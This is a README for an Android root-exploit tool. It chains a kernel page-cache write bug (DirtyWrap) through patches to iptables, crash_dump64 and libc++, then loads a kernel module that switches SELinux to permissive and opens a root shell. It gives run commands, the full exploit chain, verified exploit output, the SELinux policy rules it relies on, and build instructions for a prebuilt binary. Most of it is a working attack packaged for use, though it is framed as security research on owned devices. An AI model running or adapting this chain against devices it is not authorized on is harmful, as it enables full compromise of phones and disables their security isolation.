# DirtyWrap -> netd -> init -> vendor_modprobe -> LKM

**Android security research: a single-file, self-contained root chain for Android 16 (kernel 6.6.144-android15-8, OnePlus CPH2653), built on DirtyWrap (CVE-2026-145930).**

中文简介：一个把 DirtyWrap（CVE-2026-145930）页缓存写原语、netd 域 root shell、crash_dump64 域桥、libc++ hook、init tid=1 触发、vendor_modprobe 加载内核模块（关 SELinux + KernelSU）串起来的单文件研究工具。**仅用于安全研究，限自有/授权设备。**

**目标设备要求：** 目标设备须为运行未修补 DirtyWrap（CVE-2026-145930）内核且已加载 tls（kTLS）模块的 aarch64 Android 机型，同时具备 adb shell 权限、未关闭系统日志缓冲，且内核处于匹配的 GKI KMI、未强制校验模块签名（CONFIG_MODULE_SIG_FORCE 关闭）并保留 AOSP 默认的 crash_dump 与 init → vendor_modprobe SELinux 策略链路。

> [!WARNING]
> **Research only.** This tool sets SELinux to Permissive and loads a third-party kernel module while running. Do not use it on a daily driver or on devices you do not own. All changes are in-memory (page cache) and vanish on reboot, but the LKM + permissive SELinux window is a real security risk. Use at your own risk.

---

## What is this?

A **single static aarch64 binary** (`files/dw_netd_root_full`, ~13 MB) that takes an Android device from `adb shell` (uid 2000, `u:r:shell:s0`, SELinux Enforcing) to a full root shell in one command:

```
/data/local/tmp/dw_netd_root_full full
```

It combines two independent research efforts into one chain:

| Stage | What happens |
|---|---|
| **Stage 0** - netd root shell | DirtyWrap overwrites the page cache of `/system/bin/iptables` with a small authenticated payload. The listener on `127.0.0.1:45678` requires a per-run 128-bit token before exposing a shell; readiness probes and shutdown use separate authenticated control modes. |
| **Stage 1** - full root | The DWRoot chain (DirtyWrap port of DFRoot): overwrite `crash_dump64` with a `splicehelper` to get a `crash_dump`-domain bridge for `vendor_file` -> write `dfroot.ko` into a vendor `.so` -> hook `std::ostream::sentry` in `libc++.so` -> double-fork an orphan so init tid=1 reaps it and hits the hook -> shellcode sets `/proc/self/attr/exec = u:r:vendor_modprobe:s0` and execs `insmod` -> `dfroot.ko` sets `selinux_state = false` (SELinux permissive) and runs `bootstrap` -> `ksud late-load` (KernelSU/SukiSU, optional). |
| **Result** | SELinux is **Permissive**; `full` drops you into a root shell re-labelled to **`u:r:su:s0`** with `uid=0 gid=0 groups=0`. |

> Why "netd then init"? The netd shell is the reliable, persistent uid-0 foothold; the init/vendor_modprobe path is what actually lets a module be loaded and SELinux be switched off. The final shell is `u:r:su:s0` because a permissive SELinux lets `/proc/self/attr/exec` apply on exec.

---

## Tested on

| Item | Value |
|---|---|
| Device | OnePlus CPH2653 (OP5D55L1), Android 16 / SDK 36 |
| Kernel | `6.6.144-android15-8-g93e223c276e7-abogki500782043-4k` (KMI `android15-6.6`) |
| Build | `CPH2653_16.0.7.201(EX01)` |
| State before | `getenforce -> Enforcing`, adb shell `uid=2000 u:r:shell:s0` |
| State after | `getenforce -> Permissive`, root shell `uid=0(root) gid=0(root) groups=0(root) context=u:r:su:s0` |

Other KMI builds (android12-5.10 ... android17-6.18) are compiled and embedded, but **only android15-6.6 has been tested on real hardware**. Testers with other devices/KMIs are very welcome (see "Cross-device" below).

---

## Requirements

- Kernel in the DirtyWrap range (v4.20 .. before 6.6.165 / 6.7 etc.) with `tls` loaded (ktls). On the tested device `tls` is already in `/proc/modules`.
- adb shell access (uid 2000 is enough; no root needed to start).
- For the full chain: SELinux policy must allow `crash_dump_exec` exec (domain-wide on AOSP), `init -> vendor_modprobe` transition, and `vendor_modprobe` `sys_module` (all present on stock Android 16 / GKI).
- Developer option **"Log buffer size" must not be Off** (`persist.log.tag=S` short-circuits `LOG(INFO)` and the libc++ sentry hook would never fire).
- No KernelSU / su required. If KernelSU is absent the `ksud late-load` step is skipped and the chain still ends with SELinux permissive + full root shell.

---

## Quick start

```bash
adb push files/dw_netd_root_full /data/local/tmp/dw_netd_root_full
adb shell
chmod 755 /data/local/tmp/dw_netd_root_full
/data/local/tmp/dw_netd_root_full full
```

`full` runs stage 0 + stage 1 and then **drops you into the root shell** (prompt `:/ # `). Type `exit` to leave. If the starting shell is already `uid 0` (for example a root ADB shell), `full` skips the redundant Stage 0 netd shell and runs Stage 1 directly.

Other subcommands:

```bash
/data/local/tmp/dw_netd_root_full setup            # stage 0 only: netd-domain root shell on 127.0.0.1:45678
/data/local/tmp/dw_netd_root_full shell "id"       # run a command in the netd-domain root shell
/data/local/tmp/dw_netd_root_full shell            # interactive netd-domain root shell
/data/local/tmp/dw_netd_root_full restore          # authenticated shutdown + exact iptables restore
/data/local/tmp/dw_netd_root_full stage1           # Stage 1 only (crash_dump bridge -> libc++ hook -> LKM)
```

Every run creates a timestamped log next to the executable, named `dirtywrap_<YYYYMMDD_HHMMSS>.log` (for example `dirtywrap_20261222_222826.log`). Console stdout/stderr is mirrored to the file with per-line timestamps; the active log path is printed at startup as `[*] log file: ...`. The header also records a device snapshot: kernel/uname, Android release/SDK/build fingerprint, product/model/ABI, boot verification/SELinux state, uid/gid, page size, seccomp/capabilities, KMI hint, kallsyms route hints (`splice_to_socket`), kTLS status and presence of the exploit's key paths.

**Recovery:** reboot the device. Page-cache patches, the LKM and SELinux state all reset.

> [!IMPORTANT]
> Do **not** run `setenforce 1` inside the `u:r:su:s0` root shell. The `su` domain has no allow rules in the policy; switching back to Enforcing kills the shell immediately. Reboot to restore Enforcing instead.

---

## Verified output (clean Enforcing state after reboot)

```
[*] target resolved: /system/bin/iptables entry file offset 0x28000
[*] writing embedded payload (1028 bytes) to /system/bin/iptables @ 0x28000
payload=1028 changed=948
[*] triggering netd to re-exec iptables-restore...
[+] netd root shell is up on 127.0.0.1:45678
[*] detected KMI: android15-6.6
[+] stage files written to /data/local/tmp/dwroot (bootstrap=2166576 ksud=8704240)
[*] running stage 1 (DWRoot chain)...
=== setup ===
found ko_target: /vendor/lib64/libstagefright_aidl_bufferpool2.so
run tag: 10311
kTLS attached (DirtyWrap primitive ready)

=== exploit (patching files) ===
patch: crash_dump64 <- splicehelper (2336 bytes)
patched 2336 bytes to /apex/com.android.runtime/bin/crash_dump64+0x0
Using KMI: android15-6.6
patch: /vendor/lib64/libstagefright_aidl_bufferpool2.so <- dfroot.ko (10568 bytes)
patched 10568 bytes to /vendor/lib64/libstagefright_aidl_bufferpool2.so+0x0
Finding symbol offsets for /system/lib64/libc++.so:
BTI/PAC preamble at hook site, advancing +4
Found: hook=0xa49fc shellcode=0xf6d80 len=480
patch: /system/lib64/libc++.so <- shellcode (480 bytes)
patch: /system/lib64/libc++.so <- trampoline (4 bytes)
patched 4 bytes to /system/lib64/libc++.so+0xa49fc

=== init  ===
Triggering hook...
kernel module: launching bootstrap
bootstrap: loading config file
bootstrap: cloning zygote env
bootstrap: setting partitions ro
bootstrap: late-load OK
...
=== verify ===
selinux enforce=0 (permissive)
[+] stage 1 done. SELinux should be permissive now.
[+] dropping into root shell (uid=0, groups=0(root), u:r:su:s0, permissive). Type 'exit' to leave.
/system/bin/sh: can't find tty fd: No such device or address
/system/bin/sh: warning: won't have full job control
:/ # id
uid=0(root) gid=0(root) groups=0(root) context=u:r:su:s0
:/ # getenforce
Permissive
```

(The two `sh: can't find tty fd` lines are toybox sh complaining there is no tty on the socket; harmless.)

---

## How it works

```
shell domain (uid 2000, u:r:shell:s0, Enforcing)
 │
 ├─ Stage 0: dw_netd_root_full setup
 │    DirtyWrap (kTLS sk_msg cursor-wrap) → /system/bin/iptables @ e_entry (ELF-parsed)
 │      payload: authenticated freestanding netd_shell_payload_v2 (#PING + controlled shutdown)
 │    svc wifi / airplane-mode → netd re-forks iptables-restore → executes payload
 │    → persistent root shell on 127.0.0.1:45678 (u:r:netd:s0, uid 0)
 │
 └─ Stage 1: DWRoot chain (still shell domain, uid 2000)
      patch_helper  DirtyWrap → /apex/com.android.runtime/bin/crash_dump64 +0x0 ← splicehelper (2336B)
      patch_ko      vfork+exec crash_dump64 → crash_dump domain → splice vendor_file page
                    ← dfroot.ko (10568B) written to /vendor/lib64/libstagefright_aidl_bufferpool2.so
      patch_hook    DirtyWrap → /system/lib64/libc++.so
                    shellcode @0xf6d80 (480B) + sentryC1 @0xa49fc (4B B-branch)
      trigger       double-fork orphan → init tid=1 reaps → LOG(INFO) → std::ostream::sentry → shellcode
                    → /dev/df<pid> one-shot lock → clone grandchild
                    → /proc/self/attr/exec = u:r:vendor_modprobe:s0
                    → execve("/vendor/bin/insmod", [insmod, vendor .so])
      LKM           selinux_state = false
                    (+ patches oplus_exe_block_ret_handler / oplus_root_check_post_handler / defex if present)
                    → call_usermodehelper → /data/local/tmp/dwroot/bootstrap
      bootstrap     ksud late-load --kmi android15-6.6 --allow-shell --package-name com.sukisu.nova
                    (skipped gracefully if ksud/KernelSU is absent)
      Result        SELinux Permissive → 45678 shell re-labelled to u:r:su:s0
```

### Key SELinux facts used (AOSP / stock Android 16)

| Fact | Policy / kernel basis |
|---|---|
| Any domain can exec `crash_dump64` and transition to `crash_dump` | `typetransition domain crash_dump_exec process crash_dump` + `allow domain crash_dump_exec (file (read getattr map execute open))` |
| `crash_dump` can read `vendor_file` | `allow crash_dump vendor_file (file (ioctl read getattr lock map open watch watch_reads))` |
| Any domain can read `system_lib_file` / `system_file` | `allow domain system_lib_file (file (read getattr map execute open))` |
| `init` → `vendor_modprobe` transition | `allow init vendor_modprobe (process (transition))` |
| `vendor_modprobe` can load modules from `vendor_file` | `allow vendor_modprobe self (capability (sys_module))` + `allow vendor_modprobe vendor_file (system (module_load))` |
| `init` can set its exec context | `allow init self (process (setexec ...))` |
| Writing `selinux_state` works | `CONFIG_SECURITY_SELINUX_DEVELOP=y` + `CONFIG_RANDSTRUCT_NONE=y` (enforcing is the first field) |
| Same-KMI cross-minor-version module load | `same_magic()` skips the version string when the module has CRCs; `dfroot.ko` has an empty `__versions` so no symbol CRC check |

---

## Cross-device reuse

The single binary was designed to be reusable in two dimensions:

### 1. Same KMI family (different device / OTA, same `androidN-M.m`)

- **iptables entry offset is parsed at runtime**: reads the ELF header `e_entry` and the matching `PT_LOAD` segment, so an OTA that moves the entry no longer breaks the tool. Candidates tried in order: `/system/bin/iptables`, `/system/bin/ip6tables`, `/system/bin/iptables-restore`.
- **No device-specific restore blob**: `setup` snapshots the original bytes of the resolved iptables entry region to `/data/local/tmp/dwroot/iptables.orig` (metadata in `iptables.meta`) before patching; `restore` writes that snapshot back. If no candidate ELF entry can be parsed, `setup` refuses instead of falling back to a fixed offset.
- **KMI is auto-detected** from `uname -r` (`androidN-M.m`) and written into `dwroot.conf` as `kmi=`; the matching `dfroot.ko` is selected at runtime by `select_ko_image()`.
- **libc++.so hook is fully dynamic**: `elf_parser.c` resolves `_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_` from `.dynsym/.dynstr`, skips a leading BTI/PAC instruction, and picks a code cave in the executable segment (tail-page slack first). Same-KMI cross-minor-version module loading works because `same_magic()` skips the version string and `__versions` is empty (no symbol CRC checks).

### 2. Cross KMI (android12-5.10 ... android17-6.18)

All 9 KMI variants of `dfroot.ko` are compiled and embedded in the binary (the 8 stock variants use ddK containers, `ghcr.io/ylarod/ddk-min:<kmi>-20260828`; `android13-6.1` is built against the target's 6.1.158 kernel config):

| KMI | size | vermagic |
|---|---|---|
| android12-5.10 | 14520 | `5.10.252-dirty SMP preempt mod_unload modversions aarch64` |
| android13-5.10 | 14784 | `5.10.245 SMP preempt mod_unload modversions aarch64` |
| android13-5.15 | 13424 | `5.15.202-android13-5.15.202_r00-dirty ...` |
| android13-6.1 | 10080 | `6.1.158-g0c90679a3d25 SMP preempt mod_unload aarch64` |
| android14-5.15 | 13360 | `5.15.202-dirty ...` |
| android14-6.1 | 10120 | `6.1.166-dirty ...` |
| android15-6.6 | 10568 | `6.6.127-4k-g46a034eca005-dirty ...` |
| android16-6.12 | 11040 | `6.12.76-4k ...` |
| android17-6.18 | 11056 | `6.18.32-4k-g47cc22554442-dirty ...` |

> **Status:** only `android15-6.6` has been validated on a real device. The other 8 KMI modules are built but untested; if you have a device on one of them, please try and report.

What may still differ per OEM / kernel (and where to look):

- OEM SELinux hooks: `dfroot.c` already patches `oplus_exe_block_ret_handler`, `oplus_root_check_post_handler`, `task_defex_enforce`, `task_defex_user_exec` when present (skipped otherwise).
- `vendor_file` write target: candidate list `libstagefright_aidl_bufferpool2.so` / `libbinderdebug.so` / `libstagefrighthw.so`.
- netd re-exec trigger: `svc wifi` / `cmd connectivity airplane-mode` (rotated in `trigger_once()`).
- `init -> vendor_modprobe` transition and `vendor_modprobe` `sys_module` must exist in the OEM policy.

---

## Repository layout

```
android-root-research/
├── README.md
├── LICENSE                     # GPL-2.0 (derived from DFRoot / DWRoot)
├── build/
│   └── build.sh                # reproducible build (NDK r28c; optional ddK Docker for .ko)
├── files/                      # prebuilt artifacts (also embedded into dw_netd_root_full)
│   ├── dw_netd_root_full       # ★ single self-contained aarch64 static binary (13.2 MB)
│   ├── dfroot-*.ko             # 9 KMI variants of the LKM
│   ├── bootstrap               # usermodehelper payload (ksud late-load)
│   ├── ksud                    # SukiSU Nova v3.0.0 ksud
│   ├── splicehelper            # crash_dump64 bridge helper
│   └── netd_shell_payload_v2.bin
├── src/                        # sources
│   ├── dw_netd_root_full.c     # ★ main: stage 0 + full + ELF-parsed target + KMI detect + embedded blobs
│   ├── netd_shell_payload_v2.c # netd-domain payload (setgroups(0)/setgid(0)/setuid(0))
│   ├── exp_dw.c                # DWRoot chain: DirtyWrap write, crash_dump bridge, libcxx hook, trigger
│   ├── elf_parser.c            # dynamic symbol resolve + BTI/PAC skip + code cave
│   ├── libcxx.S / include.inc  # init tid=1 shellcode (vendor_modprobe + insmod)
│   ├── splicehelper.c / syscalls.S
│   ├── bootstrap.c
│   └── dfroot.c / Makefile     # LKM source + ddK Makefile
└── docs/                       # notes (see docs/)
```

---

## Building

Requirements: Android NDK **r28c** (or newer), Linux or macOS (bash); Docker only if you want to rebuild the `.ko`.

```bash
# 1. build the single binary (rebuilds netd payload, splicehelper and bootstrap).
# KMI modules must be newer than src/dfroot.c; ALLOW_PREBUILT_KO=1 explicitly
# overrides the stale-module guard.
NDK=/path/to/android-ndk-r28c ./build/build.sh
# -> files/dw_netd_root_full
```

The script compiles `exp_dw.c` with `-Dmain=exp_dw_main` so it links with `dw_netd_root_full.c`, then links everything statically with `-Wl,-z,max-page-size=16384`.

Rebuilding the LKM for a KMI (optional, needs Docker):

```bash
docker run --rm --pid=host --network=none -v "$PWD:/proj" \
  ghcr.io/ylarod/ddk-min:android15-6.6-20260828 \
  bash -c 'set -e; cd /proj/src; make -j$(nproc) OBJCOPY=llvm-objcopy; cp dfroot.ko /proj/files/dfroot-android15-6.6.ko'
```

Rebuilding the small blobs (optional):

```bash
CC=$NDK/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android29-clang
# splicehelper (freestanding)
$CC src/splicehelper.c src/syscalls.S -o files/splicehelper -nostdlib -static -ffreestanding     -fno-stack-protector -fomit-frame-pointer -Wl,-z,max-page-size=4096
# bootstrap (static)
$CC -O2 -static src/bootstrap.c -o files/bootstrap -Wl,-z,max-page-size=16384
# netd payload v2 (freestanding -> raw bin via ld.lld + llvm-objcopy; see src/netd_shell_payload_v2.c)
```

---

## Known limitations

- **Memory-only / temporary**: nothing is written to disk; a reboot restores everything (page cache, LKM unloaded, SELinux Enforcing). It is not a persistent root.
- **Log buffer must stay on**: "Log buffer size = Off" (`persist.log.tag=S`) stops `LOG(INFO)` and the libc++ sentry hook never fires.
- **Do not `setenforce 1`** inside the `u:r:su:s0` shell (no allow rules for `su`; the shell is killed). Reboot to restore Enforcing.
- **DirtyWrap uses two routes**: kernels with `splice_to_socket()` (>= 6.5) take the deterministic path first; older kernels fall back to the helper-thread race (records of at most 15 payload bytes, verified after every chunk). The full chain currently requires 4K kernel pages.
- **If stage 0 fails full readback verification**: the page cache may hold a previous payload or a mixed write; use `restore` with a valid snapshot or reboot before retrying.
- **Cross-KMI**: 8 of the 9 embedded `dfroot.ko` builds are untested on hardware.
- **Only tested on OnePlus CPH2653 / Android 16 / 6.6.144-android15-8**.

---

## FAQ

**Is this a permanent root?**
No. It is a memory-only, per-boot root. Reboot = clean.

**Does it need KernelSU / SukiSU?**
No. The chain works without them (ksud late-load is skipped). If a KernelSU-compatible manager is installed, `ksud late-load` runs as a bonus.

**Why does `id` show `context=u:r:su:s0` at the end?**
`full` writes `u:r:su:s0` into `/proc/self/attr/exec` before exec'ing the interactive `sh`. Because SELinux is Permissive, the requested context is applied. (The `shell` subcommand connects to the 45678 netd shell directly and stays `u:r:netd:s0`.)

**The 45678 shell died or authentication fails.**
Reboot the phone and run `full` again from a clean Enforcing state.

**Where do the components come from?**
- DirtyWrap (CVE-2026-145930) - https://agus.red/DirtyWrap
- DFRoot - https://github.com/diabl0w/DFRoot
- DWRoot (DirtyWrap port of DFRoot) - https://github.com/VoidInTheShell/DWRoot
- LSPrivilege (CVE-2026-43284 / DirtyFrag backend reference) - https://github.com/LSPosed/LSPrivilege
- SukiSU Nova ksud v3.0.0 - https://github.com/SukiSU-Nova/SukiSU-Nova

---

## Credits & License

- DirtyWrap research & PoC: Juan Agustin Niccolini (@agusnicco) - https://agus.red/DirtyWrap
- DFRoot: diabl0w - https://github.com/diabl0w/DFRoot (GPL-2.0)
- DWRoot: VoidInTheShell - https://github.com/VoidInTheShell/DWRoot (GPL-2.0)
- LSPrivilege: LSPosed - https://github.com/LSPosed/LSPrivilege (Apache-2.0) — reference for the CVE-2026-43284 DirtyFrag backend logic (16-byte aligned hook save/restore, page-cache cleanup, strict KMI matching); no upstream source is vendored.
- The netd-domain shell chain, ELF-entry / KMI auto-detection, cross-KMI packaging and single-file integration: this repo.

**License: GPL-2.0** (inherited from DFRoot/DWRoot; see `LICENSE`).

> This project is for **Android security research** only: vulnerability verification, SELinux domain isolation analysis, and kernel module loading path study. Use it only on devices you own or are authorized to test. The authors are not responsible for any misuse or damage.
